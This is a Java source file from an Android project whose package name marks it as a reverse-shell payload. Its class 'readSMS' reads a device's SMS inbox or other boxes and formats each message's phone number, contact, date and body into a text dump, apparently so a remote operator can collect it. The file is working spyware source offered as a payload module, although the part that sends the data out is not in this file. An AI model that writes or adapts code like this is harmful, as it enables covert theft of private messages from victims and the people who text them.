package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

import java.util.Date;

public class readSMS {
    Context context;

    public readSMS(Context context) {
        this.context = context;
    }

    public String readSMSBox(String box) {
        Uri SMSURI = Uri.parse("content://sms/" + box);
        Cursor cur = null;
        StringBuilder sms = new StringBuilder();
        try {
            cur = context.getContentResolver().query(SMSURI, null, null, null, null);
            if (cur != null && cur.moveToFirst()) {
                for (int i = 0; i < cur.getCount(); ++i) {
                    String iterator = String.valueOf(i);
                    String number = cur.getString(cur.getColumnIndexOrThrow("address"));
                    String date = cur.getString(cur.getColumnIndexOrThrow("date"));
                    String person = cur.getString(cur.getColumnIndexOrThrow("person"));
                    String body = cur.getString(cur.getColumnIndexOrThrow("body"));
                    Date fDate;
                    try {
                        // the SMS date column is ALREADY milliseconds since epoch
                        fDate = new Date(Long.parseLong(date));
                    } catch (NumberFormatException | NullPointerException e) {
                        fDate = new Date(0);
                    }
                    sms.append("#").append(iterator).append("\n")
                            .append("Number : ").append(number).append("\n")
                            .append("Person : ").append(person).append("\n")
                            .append("Date : ").append(fDate).append("\n")
                            .append("Body : ").append(body).append("\n\n");
                    if (!cur.moveToNext()) {
                        break;
                    }
                }
            }
        } catch (SecurityException | NullPointerException e) {
            return "";
        } finally {
            if (cur != null) {
                cur.close();
            }
        }
        return sms.toString();
    }
}
